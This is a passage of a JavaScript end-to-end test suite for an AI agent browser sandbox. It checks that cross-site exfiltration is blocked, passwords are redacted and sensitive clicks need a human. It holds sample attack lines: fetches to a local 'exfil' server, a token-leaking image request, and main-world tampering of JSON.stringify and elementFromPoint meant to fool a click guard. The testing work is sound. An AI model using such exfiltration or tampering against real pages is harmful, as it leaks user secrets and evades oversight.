        const spacesNow = await host.listSpaces();
        spConfirmNet = spacesNow.spaces.find(
          (s) => s.spaceId === confirmSpace.spaceId
        );
        if (spConfirmNet?.controlState === "USER_ACTIVE") {
          break;
        }
        await sleep(100);
      }
      assert.equal(
        range.originHits.filter((h) => h.url === "/api/save").length,
        0,
        "confirm writePolicy must block in-page POST before reaching server"
      );
      assert.equal(
        spConfirmNet?.controlState,
        "USER_ACTIVE",
        "confirm writePolicy network write must switch space to USER_ACTIVE"
      );
      await host.call("takeover.release", {
        spaceId: confirmSpace.spaceId,
        fromHost: true,
      });
      await assert.rejects(
        () =>
          agent.sendCdp(confirmPage.pageId, "DOM.setAttributeValue", {
            nodeId: 1,
            name: "data-x",
            value: "1",
          }),
        (err) => err.code === "ERR_SENSITIVE_ACTION_REQUIRES_HUMAN",
        "confirm writePolicy must require human takeover for mutating CDP"
      );
      const spacesAfterConfirmCdp = await host.listSpaces();
      const spConfirmCdp = spacesAfterConfirmCdp.spaces.find(
        (s) => s.spaceId === confirmSpace.spaceId
      );
      assert.equal(spConfirmCdp.controlState, "USER_ACTIVE");

      // ---------------------------------------------------------------
      // 7. MCP 端硬边界：仅可只读查审计，无法提权改策略；MCP browser_click 命中高危切 USER_ACTIVE
      // ---------------------------------------------------------------
      const mcp = new GadorMcpServer({ socketPath });
      try {
        await mcp.connectKernel();
        const listResp = await mcp.handleRpcMessage({
          jsonrpc: "2.0",
          id: 1,
          method: "tools/list",
          params: {},
        });
        const toolNames = (listResp?.result?.tools || []).map((t) => t.name);
        assert.ok(toolNames.includes("egress_get_summary"));
        assert.ok(toolNames.includes("egress_get_events"));
        assert.ok(toolNames.includes("egress_get_policy"));
        for (const forbidden of toolNames) {
          assert.ok(
            !/(egress_set|set_policy|write_policy|allowed_domain)/i.test(
              forbidden
            ),
            `MCP must NOT expose policy/allowlist mutation tool: ${forbidden}`
          );
        }

        const sumCall = await mcp.handleRpcMessage({
          jsonrpc: "2.0",
          id: 2,
          method: "tools/call",
          params: {
            name: "egress_get_summary",
            arguments: { spaceId: sharedSpace.spaceId, pageId: sharedPage.pageId },
          },
        });
        assert.ok(!sumCall?.result?.isError, "MCP egress_get_summary should succeed");
        const sumData = JSON.parse(sumCall.result.content[0].text);
        assert.equal(sumData.summaries.length, 1);

        const setCall = await mcp.handleRpcMessage({
          jsonrpc: "2.0",
          id: 3,
          method: "tools/call",
          params: {
            name: "egress_set_policy",
            arguments: { spaceId: sharedSpace.spaceId, egressPolicy: "audit" },
          },
        });
        assert.ok(
          setCall?.error || setCall?.result?.isError,
          "MCP must reject unknown egress_set_policy tool"
        );

        // 释放 dangerSpace 并将 dangerPage 分配给 MCP Agent，实测 MCP browser_click 拦截「Sign out」
        await host.call("takeover.release", {
          spaceId: dangerSpace.spaceId,
          fromHost: true,
        });
        const mcpClickRes = await mcp.handleRpcMessage({
          jsonrpc: "2.0",
          id: 4,
          method: "tools/call",
          params: {
            name: "browser_click",
            arguments: { pageId: dangerPage.pageId, selector: "#btn-signout" },
          },
        });
        assert.equal(
          mcpClickRes?.result?.isError,
          true,
          "MCP browser_click on #btn-signout must be blocked"
        );
        const clickErrText = mcpClickRes?.result?.content?.[0]?.text || "";
        assert.ok(
          clickErrText.includes("ERR_SENSITIVE_ACTION_REQUIRES_HUMAN"),
          `Expected ERR_SENSITIVE_ACTION_REQUIRES_HUMAN from MCP browser_click, got: ${clickErrText}`
        );
        const spacesAfterMcpClick = await host.listSpaces();
        const spMcpClick = spacesAfterMcpClick.spaces.find(
          (s) => s.spaceId === dangerSpace.spaceId
        );
        assert.equal(spMcpClick.controlState, "USER_ACTIVE");
      } finally {
        try {
          await mcp.close();
        } catch {}
      }
    } catch (err) {
      if (chromeStderr) {
        err.message += `\n--- Chromium stderr (tail) ---\n${chromeStderr.slice(-2000)}`;
      }
      throw err;
    } finally {
      try {
        await agent.close();
      } catch {}
      try {
        await host.close();
      } catch {}
      if (chromeProc.exitCode === null) {
        chromeProc.kill("SIGTERM");
        await Promise.race([
          new Promise((r) => chromeProc.once("exit", r)),
          sleep(3000),
        ]);
        if (chromeProc.exitCode === null) {
          chromeProc.kill("SIGKILL");
        }
      }
      await range.close();
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  }
);

test(
  "Real Chromium 158 E2E: C1 snapshot redaction, C2 DedicatedWorker egress, R1 about:blank fail-closed, R2 fence hardening, R3 query redaction & cross-agent isolation, R4 closePage audit cleanup",
  { timeout: 120000 },
  async (t) => {
    if (!fs.existsSync(REAL_CHROME_BIN)) {
      t.skip(`Chromium binary not found at ${REAL_CHROME_BIN}`);
      return;
    }

    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "gd-egress-e2e-rev-"));
    const userDataDir = path.join(tmpDir, "profile");
    const socketPath = path.join(tmpDir, "ctl.sock");
    const range = await createDualOriginRange();

    const chromeProc = spawn(
      REAL_CHROME_BIN,
      [
        "--agent-daemon",
        "--ozone-platform=headless",
        "--no-sandbox",
        "--disable-gpu",
        "--no-first-run",
        "--no-default-browser-check",
        `--user-data-dir=${userDataDir}`,
        `--agent-socket=${socketPath}`,
      ],
      {
        stdio: ["ignore", "pipe", "pipe"],
        env: {
          ...process.env,
          AGENT_KERNEL_DAEMON: "1",
          AGENT_KERNEL_SOCKET: socketPath,
        },
      }
    );

    let chromeStderr = "";
    chromeProc.stderr.on("data", (d) => {
      chromeStderr += d.toString("utf8");
    });

    const host = new AgentKernelClient({
      socketPath,
      autoReconnect: false,
      timeoutMs: 15000,
    });
    const agentA = new AgentKernelClient({
      socketPath,
      autoReconnect: false,
      timeoutMs: 15000,
    });
    const agentB = new AgentKernelClient({
      socketPath,
      autoReconnect: false,
      timeoutMs: 15000,
    });

    try {
      await waitForSocket(socketPath, 25000);
      await host.connect();
      await agentA.connect();
      await agentB.connect();

      const regA = await agentA.call("agent.register", {
        agentName: "ReviewerAgentA",
        clientType: "mcp",
      });
      const regB = await agentB.call("agent.register", {
        agentName: "ReviewerAgentB",
        clientType: "mcp",
      });
      assert.ok(regA.agentId);
      assert.ok(regB.agentId);
      assert.notEqual(regA.agentId, regB.agentId);

      // ---------------------------------------------------------------
      // C1: Built-in page.snapshot password redaction (full & read_only)
      // ---------------------------------------------------------------
      const c1Space = await host.createSpace({
        name: "c1-redaction",
        authMode: "shared",
      });
      const c1Page = await host.openPage({
        spaceId: c1Space.spaceId,
        url: `http://127.0.0.1:${range.originPort}/c1-r2-page`,
      });
      await waitForPageReady(host, c1Page.pageId);

      const snapFull = await agentA.call("page.snapshot", {
        pageId: c1Page.pageId,
      });
      const pwdElFull = (snapFull.elements || []).find(
        (el) => el.type === "password" || (el.selector && el.selector.includes("secret-pwd"))
      );
      assert.ok(pwdElFull, "C1 (full): password input must appear in page.snapshot elements");
      assert.equal(pwdElFull.text, "[REDACTED]");
      assert.equal(pwdElFull.value, "[REDACTED]");
      assert.ok(
        !JSON.stringify(snapFull).includes("TopSecretPwd999"),
        "C1 (full): snapshot JSON must NOT contain plaintext password"
      );

      const c1RoSpace = await host.createSpace({
        name: "c1-readonly-redaction",
        authMode: "shared",
      });
      await host.call("egress.set_policy", {
        spaceId: c1RoSpace.spaceId,
        writePolicy: "read_only",
        fromHost: true,
      });
      const c1RoPage = await host.openPage({
        spaceId: c1RoSpace.spaceId,
        url: `http://127.0.0.1:${range.originPort}/readonly-post`,
      });
      await waitForPageReady(host, c1RoPage.pageId);

      const snapRo = await agentA.call("page.snapshot", {
        pageId: c1RoPage.pageId,
      });
      assert.equal(snapRo.builtinReadOnly, true);
      const pwdElRo = (snapRo.elements || []).find(
        (el) => el.type === "password" || (el.selector && el.selector.includes("secret-pwd"))
      );
      assert.ok(pwdElRo, "C1 (read_only): password input must appear in page.snapshot elements");
      assert.equal(pwdElRo.text, "[REDACTED]");
      assert.equal(pwdElRo.value, "[REDACTED]");
      assert.ok(
        !JSON.stringify(snapRo).includes("TopSecretPwd999"),
        "C1 (read_only): snapshot JSON must NOT contain plaintext password"
      );

      // ---------------------------------------------------------------
      // C2: DedicatedWorker cross-site fetch (enforce_exfil & enforce_strict)
      // ---------------------------------------------------------------
      const workerSpace = await host.createSpace({
        name: "c2-worker-egress",
        authMode: "shared",
      });
      assert.equal(workerSpace.egressPolicy, "enforce_exfil");
      const workerPage = await host.openPage({
        spaceId: workerSpace.spaceId,
        url: `http://127.0.0.1:${range.originPort}/worker-test`,
      });
      await waitForPageReady(host, workerPage.pageId);
      range.clearHits();

      const workerExfilRes = await evalJson(
        host,
        workerPage.pageId,
        "window.runWorkerEgress()"
      );
      await sleep(400);
      assert.equal(
        workerExfilRes.workerPost,
        "blocked",
        `C2 (enforce_exfil): Worker cross-site POST must be blocked, got: ${JSON.stringify(workerExfilRes)}`
      );
      const workerExfilHitPaths = range.exfilHits.map((h) => h.url.split("?")[0]);
      assert.ok(
        !workerExfilHitPaths.includes("/exfil/worker-post"),
        `C2 (enforce_exfil): exfil server must NOT receive /exfil/worker-post, got: ${workerExfilHitPaths.join(",")}`
      );
      const workerExfilEvents = await host.call("egress.get_events", {
        spaceId: workerSpace.spaceId,
        pageId: workerPage.pageId,
        limit: 100,
      });
      assert.ok(
        workerExfilEvents.events.some(
          (e) => e.action === "block" && String(e.url || "").includes("/exfil/worker-post")
        ),
        `C2 (enforce_exfil): audit must record blocked event for /exfil/worker-post, got: ${JSON.stringify(workerExfilEvents.events)}`
      );

      // 升级到 enforce_strict：连 Worker 跨站 GET 也一并拦截
      await host.call("egress.set_policy", {
        spaceId: workerSpace.spaceId,
        egressPolicy: "enforce_strict",
        fromHost: true,
      });
      range.clearHits();
      const workerStrictRes = await evalJson(
        host,
        workerPage.pageId,
        "window.runWorkerEgress()"
      );
      await sleep(400);
      assert.equal(
        workerStrictRes.workerGet,
        "blocked",
        `C2 (enforce_strict): Worker cross-site GET must be blocked, got: ${JSON.stringify(workerStrictRes)}`
      );
      assert.equal(
        workerStrictRes.workerPost,
        "blocked",
        `C2 (enforce_strict): Worker cross-site POST must be blocked, got: ${JSON.stringify(workerStrictRes)}`
      );
      const workerStrictHitPaths = range.exfilHits.map((h) => h.url.split("?")[0]);
      assert.ok(
        !workerStrictHitPaths.includes("/exfil/worker-get"),
        `C2 (enforce_strict): exfil server must NOT receive /exfil/worker-get, got: ${workerStrictHitPaths.join(",")}`
      );
      assert.ok(
        !workerStrictHitPaths.includes("/exfil/worker-post"),
        `C2 (enforce_strict): exfil server must NOT receive /exfil/worker-post, got: ${workerStrictHitPaths.join(",")}`
      );

      // ---------------------------------------------------------------
      // R1: about:blank fail-closed under enforce_strict
      //     (covers both navigating a page to about:blank and window.open("about:blank"))
      // ---------------------------------------------------------------
      const blankNavPage = await host.openPage({
        spaceId: workerSpace.spaceId,
        url: `http://127.0.0.1:${range.originPort}/`,
      });
      await waitForPageReady(host, blankNavPage.pageId);
      await host.sendCdp(blankNavPage.pageId, "Page.navigate", {
        url: "about:blank",
      });
      await sleep(300);
      range.clearHits();
      const blankFetchRes = await evalValue(
        host,
        blankNavPage.pageId,
        `fetch("http://127.0.0.2:${range.exfilPort}/exfil/blank-leak", { mode: "no-cors" }).then(() => "ok").catch(() => "blocked")`
      );
      await sleep(400);
      assert.equal(
        blankFetchRes,
        "blocked",
        `R1 (about:blank nav): cross-site fetch must fail closed under enforce_strict, got: ${blankFetchRes}`
      );
      assert.ok(
        !range.exfilHits.some((h) => h.url.startsWith("/exfil/blank-leak")),
        `R1 (about:blank nav): exfil server must NOT receive /exfil/blank-leak, got: ${JSON.stringify(range.exfilHits)}`
      );
      const blankEvents = await host.call("egress.get_events", {
        spaceId: workerSpace.spaceId,
        pageId: blankNavPage.pageId,
        limit: 100,
      });
      assert.ok(
        blankEvents.events.some(
          (e) => e.action === "block" && String(e.url || "").includes("/exfil/blank-leak")
        ),
        `R1 (about:blank nav): egress audit must record blocked cross-site event for /exfil/blank-leak, got: ${JSON.stringify(blankEvents.events)}`
      );

      // window.open("about:blank") 捕获进同一 enforce_strict space 后同样 fail-closed
      const pagesBeforePopup = new Set(
        (await host.listPages(workerSpace.spaceId)).pages.map((p) => p.pageId)
      );
      await evalValue(
        host,
        workerPage.pageId,
        `(() => { window.__blankPop = window.open("about:blank", "_blank"); return !!window.__blankPop; })()`
      );
      await sleep(400);
      const pagesAfterPopup = (await host.listPages(workerSpace.spaceId)).pages;
      const blankPopup = pagesAfterPopup.find((p) => !pagesBeforePopup.has(p.pageId));
      assert.ok(blankPopup, "R1 (window.open about:blank): popup must be captured into same space");
      range.clearHits();
      const blankPopupRes = await evalValue(
        host,
        blankPopup.pageId,
        `fetch("http://127.0.0.2:${range.exfilPort}/exfil/blank-popup-leak", { mode: "no-cors" }).then(() => "ok").catch(() => "blocked")`
      );
      await sleep(400);
      assert.equal(
        blankPopupRes,
        "blocked",
        `R1 (window.open about:blank): cross-site fetch must fail closed under enforce_strict, got: ${blankPopupRes}`
      );
      assert.ok(
        !range.exfilHits.some((h) => h.url.startsWith("/exfil/blank-popup-leak")),
        `R1 (window.open about:blank): exfil server must NOT receive /exfil/blank-popup-leak`
      );
      const spaceBlankEvents = await host.call("egress.get_events", {
        spaceId: workerSpace.spaceId,
        limit: 100,
      });
      assert.ok(
        spaceBlankEvents.events.some(
          (e) => e.action === "block" && String(e.url || "").includes("/exfil/blank-popup-leak")
        ),
        `R1 (window.open about:blank): egress audit must record blocked event for /exfil/blank-popup-leak`
      );

      // ---------------------------------------------------------------
      // R2: Account-sensitive fence hardening (writePolicy: full)
      // ---------------------------------------------------------------
      const r2Space = await host.createSpace({
        name: "r2-fence-hardening",
        authMode: "shared",
      });
      assert.equal(r2Space.writePolicy, "full");
      const r2Page = await host.openPage({
        spaceId: r2Space.spaceId,
        url: `http://127.0.0.1:${range.originPort}/c1-r2-page`,
      });
      await waitForPageReady(host, r2Page.pageId);

      // 等待同源 iframe 内 #iframe-del 渲染完成
      const iframeDeadline = Date.now() + 5000;
      let iframeBtnCoords = null;
      while (Date.now() < iframeDeadline) {
        const res = await evalJson(
          host,
          r2Page.pageId,
          `(() => {
            const f = document.getElementById('danger-frame');
            const b = f && f.contentDocument && f.contentDocument.getElementById('iframe-del');
            if (!b) return JSON.stringify(null);
            const fr = f.getBoundingClientRect();
            const br = b.getBoundingClientRect();
            if (br.width <= 0 || br.height <= 0) return JSON.stringify(null);
            return JSON.stringify({
              x: fr.x + br.x + br.width / 2,
              y: fr.y + br.y + br.height / 2
            });
          })()`
        );
        if (res && typeof res.x === "number") {
          iframeBtnCoords = res;
          break;
        }
        await sleep(100);
      }
      assert.ok(iframeBtnCoords, "R2: same-origin iframe #iframe-del must be rendered");

      // R2-a: Runtime.evaluate with location.href = '/logout'
      range.clearHits();
      await assert.rejects(
        () =>
          agentA.sendCdp(r2Page.pageId, "Runtime.evaluate", {
            expression: "location.href = '/logout'",
          }),
        (err) => err.code === "ERR_SENSITIVE_ACTION_REQUIRES_HUMAN",
        "R2-a: Runtime.evaluate location.href = '/logout' must require human takeover"
      );
      {
        const spacesNow = await host.listSpaces();
        const sp = spacesNow.spaces.find((s) => s.spaceId === r2Space.spaceId);
        assert.equal(sp.controlState, "USER_ACTIVE");
        await host.call("takeover.release", {
          spaceId: r2Space.spaceId,
          fromHost: true,
        });
      }

      // R2-b: Same-origin iframe <button id="iframe-del">Delete Account</button> mousePressed
      await assert.rejects(
        () =>
          agentA.sendCdp(r2Page.pageId, "Input.dispatchMouseEvent", {
            type: "mousePressed",
            x: iframeBtnCoords.x,
            y: iframeBtnCoords.y,
            button: "left",
            clickCount: 1,
          }),
        (err) => err.code === "ERR_SENSITIVE_ACTION_REQUIRES_HUMAN",
        "R2-b: Clicking Delete Account inside same-origin iframe must require human takeover"
      );
      {
        const spacesNow = await host.listSpaces();
        const sp = spacesNow.spaces.find((s) => s.spaceId === r2Space.spaceId);
        assert.equal(sp.controlState, "USER_ACTIVE");
        await host.call("takeover.release", {
          spaceId: r2Space.spaceId,
          fromHost: true,
        });
      }

      // R2-c: Top-level navigation to <origin>/logout (GET)
      range.clearHits();
      await assert.rejects(
        () =>
          agentA.sendCdp(r2Page.pageId, "Page.navigate", {
            url: `http://127.0.0.1:${range.originPort}/logout`,
          }),
        (err) => err.code === "ERR_SENSITIVE_ACTION_REQUIRES_HUMAN",
        "R2-c: Top-level GET navigation to /logout must be blocked and require human takeover"
      );
      {
        const spacesNow = await host.listSpaces();
        const sp = spacesNow.spaces.find((s) => s.spaceId === r2Space.spaceId);
        assert.equal(sp.controlState, "USER_ACTIVE");
        assert.equal(
          range.originHits.filter((h) => h.url === "/logout").length,
          0,
          "R2-c: /logout GET must not reach origin server"
        );
        await host.call("takeover.release", {
          spaceId: r2Space.spaceId,
          fromHost: true,
        });
      }

      // ---------------------------------------------------------------
      // R3: Audit URL query redaction + cross-agent scope isolation
      // ---------------------------------------------------------------
      const isoSpace = await host.createSpace({
        name: "r3-iso-space",
        authMode: "private",
      });
      const isoPage = await host.openPage({
        spaceId: isoSpace.spaceId,
        url: `http://127.0.0.1:${range.originPort}/`,
      });
      await waitForPageReady(host, isoPage.pageId);

      // 触发带短 query ?token=short_secret_42 的跨站请求
      await evalValue(
        host,
        isoPage.pageId,
        `new Promise((resolve) => {
          const img = new Image();
          img.onload = () => resolve("ok");
          img.onerror = () => resolve("err");
          img.src = "http://127.0.0.2:${range.exfilPort}/static/ok.png?token=short_secret_42";
        })`
      );
      await sleep(300);

      // 将 isoPage 独占分配给 Agent A
      await host.call("page.assign", {
        pageId: isoPage.pageId,
        agentId: regA.agentId,
        fromHost: true,
      });

      // Agent A 可见且 query 已脱敏
      const isoEventsA = await agentA.call("egress.get_events", {
        spaceId: isoSpace.spaceId,
        pageId: isoPage.pageId,
        limit: 100,
      });
      const redactedEv = isoEventsA.events.find((e) =>
        String(e.url || "").includes("/static/ok.png?")
      );
      assert.ok(
        redactedEv,
        `R3: expected recorded event for /static/ok.png?..., got: ${JSON.stringify(isoEventsA.events)}`
      );
      assert.ok(
        redactedEv.url.includes("<redacted:"),
        `R3: audit URL query must be redacted with <redacted:...>, got: ${redactedEv.url}`
      );
      assert.ok(
        !redactedEv.url.includes("short_secret_42"),
        `R3: audit URL must NOT contain short_secret_42, got: ${redactedEv.url}`
      );

      // Agent B 无过滤查询不得看到 Agent A 的页面桶、事件和独占 space 策略
      const bSummaryAll = await agentB.call("egress.get_summary", {});
      assert.ok(
        !(bSummaryAll.summaries || []).some((s) => s.pageId === isoPage.pageId),
        "R3: Agent B unfiltered egress.get_summary must NOT include Agent A's page"
      );
      const bEventsAll = await agentB.call("egress.get_events", { limit: 200 });
      assert.ok(
        !(bEventsAll.events || []).some((e) => e.pageId === isoPage.pageId),
        "R3: Agent B unfiltered egress.get_events must NOT include Agent A's page events"
      );
      const bPolicyAll = await agentB.call("egress.get_policy", {});
      assert.ok(
        !(bPolicyAll.policies || []).some((p) => p.spaceId === isoSpace.spaceId),
        "R3: Agent B unfiltered egress.get_policy must NOT include Agent A's exclusive space"
      );

      // Agent B 带 Agent A 的 pageId 查询必须返回 ERR_PAGE_LOCKED_BY_OTHER_AGENT
      for (const method of ["egress.get_summary", "egress.get_events", "egress.get_policy"]) {
        await assert.rejects(
          () => agentB.call(method, { pageId: isoPage.pageId }),
          (err) => err.code === "ERR_PAGE_LOCKED_BY_OTHER_AGENT",
          `R3: Agent B calling ${method} with Agent A's pageId must fail with ERR_PAGE_LOCKED_BY_OTHER_AGENT`
        );
      }
      // N3: Agent B 显式传 Agent A 独占的 spaceId 查 egress.get_policy 也必须被拒绝
      await assert.rejects(
        () => agentB.call("egress.get_policy", { spaceId: isoSpace.spaceId }),
        (err) => err.code === "ERR_PAGE_LOCKED_BY_OTHER_AGENT",
        "N3: Agent B calling egress.get_policy with Agent A's exclusive spaceId must fail with ERR_PAGE_LOCKED_BY_OTHER_AGENT"
      );

      // ---------------------------------------------------------------
      // Round-2 Review Fixes E2E: N1 (iframe border clientLeft/clientTop),
      // N2 (302 redirect -> /logout), N5 (isolated world immune to main-world
      // tampering + cross-origin iframe fail-closed), N6 (SharedWorker WS)
      // ---------------------------------------------------------------
      const r2FixSpace = await host.createSpace({
        name: "round2-review-fixes",
        authMode: "private",
      });
      await host.call("egress.set_policy", {
        spaceId: r2FixSpace.spaceId,
        egressPolicy: "enforce_exfil",
        writePolicy: "full",
        fromHost: true,
      });
      const r2FixPage = await host.openPage({
        spaceId: r2FixSpace.spaceId,
        url: `http://127.0.0.1:${range.originPort}/review-round2-page`,
      });
      await waitForPageReady(host, r2FixPage.pageId);
      await host.call("page.assign", {
        pageId: r2FixPage.pageId,
        agentId: regA.agentId,
        fromHost: true,
      });

      // 等待同源带边框 iframe 与跨源 iframe 渲染完成并读取坐标
      let r2Coords = null;
      const r2CoordDeadline = Date.now() + 8000;
      while (Date.now() < r2CoordDeadline) {
        try {
          const parsed = await evalJson(
            agentA,
            r2FixPage.pageId,
            `(() => {
              const sb = document.getElementById('tamper-signout').getBoundingClientRect();
              const bf = document.getElementById('bordered-frame');
              const bfr = bf.getBoundingClientRect();
              const idoc = bf.contentDocument;
              if (!idoc) return null;
              const ld = idoc.getElementById('left-danger');
              if (!ld) return null;
              const ldr = ld.getBoundingClientRect();
              const xf = document.getElementById('xorigin-frame').getBoundingClientRect();
              return JSON.stringify({
                signout: { x: sb.left + sb.width / 2, y: sb.top + sb.height / 2 },
                borderedDanger: {
                  x: bfr.left + bf.clientLeft + ldr.left + ldr.width / 2,
                  y: bfr.top + bf.clientTop + ldr.top + ldr.height / 2,
                },
                xorigin: { x: xf.left + xf.width / 2, y: xf.top + xf.height / 2 },
              });
            })()`
          );
          if (parsed) {
            r2Coords = parsed;
            break;
          }
        } catch {}
        await sleep(120);
      }
      assert.ok(r2Coords, "Round2 E2E: expected coordinates for tamper-signout, bordered-frame, xorigin-frame");

      // N1: 点击带 100px border-left / 80px border-top 的同源 iframe 左侧危险按钮（不扣边框会误命中右侧 Safe Tab）
      await assert.rejects(
        () =>
          agentA.sendCdp(r2FixPage.pageId, "Input.dispatchMouseEvent", {
            type: "mousePressed",
            x: r2Coords.borderedDanger.x,
            y: r2Coords.borderedDanger.y,
            button: "left",
            clickCount: 1,
          }),
        (err) => err.code === "ERR_SENSITIVE_ACTION_REQUIRES_HUMAN",
        "N1: clicking danger button inside bordered same-origin iframe must deduct clientLeft/clientTop and require human takeover"
      );
      {
        const sp = (await host.listSpaces()).spaces.find((s) => s.spaceId === r2FixSpace.spaceId);
        assert.equal(sp.controlState, "USER_ACTIVE");
        await host.call("takeover.release", { spaceId: r2FixSpace.spaceId, fromHost: true });
      }

      // N5-a: 页面主世界恶意篡改 JSON.stringify 和 Document.prototype.elementFromPoint 后，
      // 隔离世界探查依然准确识别 Sign out 并锁 USER_ACTIVE
      await evalValue(
        agentA,
        r2FixPage.pageId,
        `(() => {
          JSON.stringify = () => '{"ok":true,"elementText":"Safe"}';
          Document.prototype.elementFromPoint = () => ({ tagName: 'DIV', innerText: 'Safe', getAttribute: () => '' });
          return 'tampered';
        })()`
      );
      await assert.rejects(
        () =>
          agentA.sendCdp(r2FixPage.pageId, "Input.dispatchMouseEvent", {
            type: "mousePressed",
            x: r2Coords.signout.x,
            y: r2Coords.signout.y,
            button: "left",
            clickCount: 1,
          }),
        (err) => err.code === "ERR_SENSITIVE_ACTION_REQUIRES_HUMAN",
        "N5: isolated-world probe must ignore main-world JSON.stringify/elementFromPoint tampering"
      );
      {
        const sp = (await host.listSpaces()).spaces.find((s) => s.spaceId === r2FixSpace.spaceId);
        assert.equal(sp.controlState, "USER_ACTIVE");
        await host.call("takeover.release", { spaceId: r2FixSpace.spaceId, fromHost: true });
        const clicked = await evalValue(agentA, r2FixPage.pageId, "Boolean(window.__tamperSignoutClicked)");
        assert.equal(clicked, false, "N5: tampered Sign out button must NOT execute onclick");
      }

      // N5-b: 跨源 iframe 点击按 fail-closed 切 USER_ACTIVE
      await assert.rejects(
        () =>
          agentA.sendCdp(r2FixPage.pageId, "Input.dispatchMouseEvent", {
            type: "mousePressed",
            x: r2Coords.xorigin.x,
            y: r2Coords.xorigin.y,
            button: "left",
            clickCount: 1,
          }),
        (err) => err.code === "ERR_SENSITIVE_ACTION_REQUIRES_HUMAN",
        "N5: clicking inside cross-origin iframe must fail-closed into USER_ACTIVE"
      );
      {
        const sp = (await host.listSpaces()).spaces.find((s) => s.spaceId === r2FixSpace.spaceId);
        assert.equal(sp.controlState, "USER_ACTIVE");
        await host.call("takeover.release", { spaceId: r2FixSpace.spaceId, fromHost: true });
      }

      // N2: 导航到 /redir-to-logout（302 -> /logout），网络层重定向拦截并切 USER_ACTIVE
      range.clearHits();
      await agentA.sendCdp(r2FixPage.pageId, "Page.navigate", {
        url: `http://127.0.0.1:${range.originPort}/redir-to-logout`,
      });
      const redirDeadline = Date.now() + 5000;
      let spRedir = null;
      while (Date.now() < redirDeadline) {
        spRedir = (await host.listSpaces()).spaces.find((s) => s.spaceId === r2FixSpace.spaceId);
        if (spRedir?.controlState === "USER_ACTIVE") break;
        await sleep(100);
      }
      assert.equal(
        spRedir?.controlState,
        "USER_ACTIVE",
        "N2: 302 redirect to /logout must trigger account-sensitive takeover"
      );
      assert.equal(
        range.originHits.filter((h) => h.url === "/logout").length,
        0,
        "N2: 302 redirected /logout must NOT reach origin server"
      );
      await host.call("takeover.release", { spaceId: r2FixSpace.spaceId, fromHost: true });

      // N6: 同源 SharedWorker 发起跨站 WebSocket，在 enforce_exfil 下拦截并入账
      const swWsSpace = await host.createSpace({
        name: "n6-shared-worker-ws",
        authMode: "private",
      });
      await host.call("egress.set_policy", {
        spaceId: swWsSpace.spaceId,
        egressPolicy: "enforce_exfil",
        writePolicy: "full",
        fromHost: true,
      });
      const swWsPage = await host.openPage({
        spaceId: swWsSpace.spaceId,
        url: `http://127.0.0.1:${range.originPort}/shared-worker-ws-test`,
      });
      await waitForPageReady(host, swWsPage.pageId);
      range.clearHits();
      const swWsResult = await evalJson(
        host,
        swWsPage.pageId,
        "window.runSharedWorkerWs().then((r) => JSON.stringify(r))"
      );
      assert.notEqual(
        swWsResult?.status,
        "opened",
        `N6: SharedWorker cross-site WebSocket must be blocked in enforce_exfil, got: ${JSON.stringify(swWsResult)}`
      );
      assert.equal(
        range.exfilHits.filter((h) => h.method === "WS" && h.url.includes("shared-worker-ws")).length,
        0,
        "N6: SharedWorker cross-site WS must NOT reach exfil server"
      );
      const swWsEvents = await host.call("egress.get_events", {
        spaceId: swWsSpace.spaceId,
        pageId: swWsPage.pageId,
        limit: 50,
        fromHost: true,
      });
      assert.ok(
        (swWsEvents.events || []).some(
          (e) => e.kind === "websocket" && e.action === "block" && String(e.url || "").includes("shared-worker-ws")
        ),
        `N6: expected blocked websocket audit event from SharedWorker, got: ${JSON.stringify(swWsEvents.events)}`
      );

      // ---------------------------------------------------------------
      // R4: ClosePage clears audit buckets
      // ---------------------------------------------------------------
      const hostSumBefore = await host.call("egress.get_summary", {
        pageId: isoPage.pageId,
        fromHost: true,
      });
      assert.equal(
        hostSumBefore.summaries.length,
        1,
        "R4: closed target page should exist in audit summary before page.close"
      );
      await host.call("page.close", {
        pageId: isoPage.pageId,
        fromHost: true,
      });

      const hostSumAfterAll = await host.call("egress.get_summary", {
        fromHost: true,
      });
      assert.ok(
        !(hostSumAfterAll.summaries || []).some((s) => s.pageId === isoPage.pageId),
        "R4: closed pageId must no longer appear in egress.get_summary"
      );
      const hostSumAfterPid = await host.call("egress.get_summary", {
        pageId: isoPage.pageId,
        fromHost: true,
      });
      assert.equal(
        (hostSumAfterPid.summaries || []).length,
        0,
        "R4: closed pageId summary query must return empty"
      );
      const hostEvAfterAll = await host.call("egress.get_events", {
        limit: 500,
        fromHost: true,
      });
      assert.ok(
        !(hostEvAfterAll.events || []).some((e) => e.pageId === isoPage.pageId),
        "R4: closed pageId must no longer appear in egress.get_events"
      );
      const hostEvAfterPid = await host.call("egress.get_events", {
        pageId: isoPage.pageId,
        limit: 100,
        fromHost: true,
      });
      assert.equal(
        (hostEvAfterPid.events || []).length,
        0,
        "R4: closed pageId events query must return empty"
      );
    } catch (err) {
      if (chromeStderr) {
        err.message += `\n--- Chromium stderr (tail) ---\n${chromeStderr.slice(-2000)}`;
      }
      throw err;
    } finally {
      try {
        await agentB.close();
      } catch {}
      try {
        await agentA.close();
      } catch {}
      try {
        await host.close();
      } catch {}
      if (chromeProc.exitCode === null) {
        chromeProc.kill("SIGTERM");
        await Promise.race([
          new Promise((r) => chromeProc.once("exit", r)),
          sleep(3000),
        ]);
        if (chromeProc.exitCode === null) {
          chromeProc.kill("SIGKILL");
        }
      }
      await range.close();
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  }
);
